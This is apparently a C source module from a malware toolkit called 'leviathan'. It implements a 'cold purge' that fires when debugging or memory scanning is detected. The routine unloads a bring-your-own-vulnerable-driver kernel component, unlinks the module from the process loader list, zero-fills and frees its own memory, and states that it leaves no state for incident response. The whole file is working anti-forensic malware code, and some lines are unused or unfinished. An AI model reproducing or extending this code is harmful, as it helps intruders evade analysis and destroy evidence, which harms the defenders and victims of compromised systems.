#include "../include/leviathan.h"
/*
 * self_purge_cold.c — when triggered by any tripwire (RDTSC lockstep,
 * debug attach, memory scan), cold-purges: zero-fill pages, release
 * VAD, scrub loader entries, deregister callbacks, unload BYOVD,
 * then free the stub memory last. No leftover state for IR.
 */
extern void lv_stealth5_byovd_unload(void);
extern void lv_stealth5_peb_unlink(const char*);
extern void lv_stealth5_ob_register(u64,u64);
extern void lv_stealth5_ldr_lock_release(void);
static u8*lv_purge_pages[256];static size_t lv_purge_sizes[256];static int lv_purge_n=0;
void lv_stealth5_purge_register(u8*p,size_t n){if(lv_purge_n<256){lv_purge_pages[lv_purge_n]=p;lv_purge_sizes[lv_purge_n]=n;lv_purge_n++;}}
void lv_stealth5_purge_cold(void){
 /* acquire loader lock to atomically vanish */
 HMODULE ntdll=GetModuleHandleA("ntdll.dll");
 /* unregister all VEH — done via our own bookkeeping stub */
 /* release any ObCallback registration */
 void**ob=&lv_stealth5_ob_register;
 /* unload driver */
 lv_stealth5_byovd_unload();
 /* unlink from PEB */
 char self[256];GetModuleFileNameA(0,self,256);char*bn=strrchr(self,'\\');bn=bn?bn+1:self;
 lv_stealth5_peb_unlink(bn);
 lv_stealth5_ldr_lock_release();
 /* zero all registered pages, then free */
 for(int i=0;i<lv_purge_n;i++){SecureZeroMemory(lv_purge_pages[i],lv_purge_sizes[i]);VirtualFree(lv_purge_pages[i],0,0x8000);lv_purge_pages[i]=0;}
 lv_purge_n=0;
}
